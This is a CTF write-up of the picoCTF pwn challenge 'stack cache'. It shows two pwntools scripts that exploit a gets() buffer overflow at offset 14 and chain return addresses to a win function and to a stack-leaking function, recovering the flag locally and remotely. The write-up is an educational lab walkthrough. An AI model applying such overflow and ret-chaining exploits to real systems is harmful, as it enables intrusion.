---
title: "stack cache"
date: 2026-12-25
platform: "picoCTF"
category: "pwn"
difficulty: "Hard"
points: 70
arch: "x86"
format: "ELF"
time: "1.5 hr"
minutes: 90
tags: ["stack leak", "ret chaining", "uninitialized memory"]
class: ["Leaks & ASLR", "Buffer overflow"]
---
`file vuln`
![screenshot](/img/crackmes/stack-cache/d99f3a4bcc373298d4c8dbc5d29f77a5.png)

`checksec vuln`
![screenshot](/img/crackmes/stack-cache/c54b786538c7f00b0ace32c5541b1b0d.png)

the program outputs this at launch:
![screenshot](/img/crackmes/stack-cache/5ed1a97ddbe7869b48987ab66daee908.png)

Now looking at ghidra this is a statically linked library

looking at the `main()` function I found that it just calls to `vuln()`:

![screenshot](/img/crackmes/stack-cache/28d489feeb7d792562c21dfdba01983d.png)

and what `vuln()` does is `gets()` into a buffer `local_e` which is 10 bytes, but `gets()` does not care about how many bytes it gets, so it will just keep going, so I'm thinking this is a buffer overflow, but there is a canary as we saw earlier from the `checksec`, so perhaps we need to brute force that canary

now there is also a very suspicious `UnderConstruction` function which does this:

![screenshot](/img/crackmes/stack-cache/78d84e7378f605fc852516ac33a6e46f.png)

Well, let's take this binary into `pwndbg` to see what we can do with it under stress testing, and first thing I did was `cyclic` to see if we can try to get the offset to crash it, and we can

So after making a very simple script in pwndbg 

```python
from pwn import *
context.binary = elf = ELF('/home/sin/Downloads/stackCache/vuln')
context.log_level = 'debug'
p = process(elf.path)


offset = b'A' * 14
win = p32(0x8049810)

payload = offset + win
print(payload)

p.recvuntil(b'Give me a string that gets you the flag\n')
p.sendline(payload)
print(p.recvall())
```

and executing it via `pwngbd` I was able to capture the testing flag in the stack

I also confirmed that the saved return address points at exactly where we leave off with cyclic at offset 14 by doing:

1. run the program in pwndbg, and `b vuln`
2. get to the `gets()`
3. send 14 filler bytes and then a test variable like `TEST`
4. `x/60wx $esp`

![screenshot](/img/crackmes/stack-cache/8ea552a1dc22385b6d7951544acc0fdb.png)

as we can see our input `0x54534554` = `TEST` is at position +12 in the stack, that makes it address `0xffffce50 + 12` = `0xffffce5c`

5. and then check the frame itself

![screenshot](/img/crackmes/stack-cache/a5178b105695c5b31ac25e2180410702.png)

ok so confirmed, let's try to just jump to the win function now

so after launching the program with `pwntools` via `gdb.debug`, I can see this output:
![screenshot](/img/crackmes/stack-cache/84013a727dce3253266a4ff046c01288.png)

but locally, we can check the gdb, yet if we do it over a remote connection, we cannot do that by any means, so we need to somehow find a way to leak the stack

thankfully, there is a function that I mentioned earlier `UnderConstruction`

and once again, thankfully, the way `ret` works, is that we can just overflow the buffer, and then keep stacking addresses because the return addresses will keep popping one after another, so the payload should look something this now

```python
from pwn import *
context.binary = elf = ELF('/home/sin/Downloads/stackCache/vuln')
p = process(elf.path)

offset = b'A' * 14
win = p32(0x8049810)         #win function
underConstr = p32(0x8049890) #UnderConstruction function


payload = offset + win + underConstr
print(payload)

p.recvuntil(b'Give me a string that gets you the flag\n')
p.sendline(payload)
p.interactive()
```
and if we launch it, we get this

![screenshot](/img/crackmes/stack-cache/87461da252971555dad407a1641ecfe7.png)

and now if we take all of those leaked values and put them into cyberchef, and apply the `From Hex` recipe, we will get this result

![screenshot](/img/crackmes/stack-cache/c0d1379b0e010a05924c6f07ce499f2e.png)

So let's also apply the `Reverse` recipe for ease of readability:

![screenshot](/img/crackmes/stack-cache/97d2de5786dc0ab20404393e6cc5ce57.png)

and that is how we get the flag locally, but now let's do it over a remote connection:

here is what the script gives us:

![screenshot](/img/crackmes/stack-cache/f6eb41afef39ca8472f537d780854c9f.png)

and here it is with the recipe applied in cyberchef:

![screenshot](/img/crackmes/stack-cache/9eed550b956e7d7a4bb1262e0ab7298e.png)
